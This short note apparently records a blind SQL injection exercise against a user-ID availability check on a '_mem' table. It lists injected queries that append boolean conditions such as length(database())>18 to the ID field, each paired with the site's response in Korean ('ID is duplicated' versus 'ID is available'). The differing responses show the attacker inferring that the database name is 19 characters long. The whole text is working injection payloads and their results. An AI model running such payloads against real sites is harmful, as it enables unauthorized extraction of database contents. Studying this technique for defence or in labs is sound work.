select * from _mem where id='user' and '1'='1'

select * from _mem where id='asdads' or length(database())>18 and '1'='1'
=> 아이디는 중복됩니다.
다른 아이디를 사용해 주세요!
select * from _mem where id='asdads' or length(database())>19 and '1'='1'
=> 아이디는 사용 가능합니다.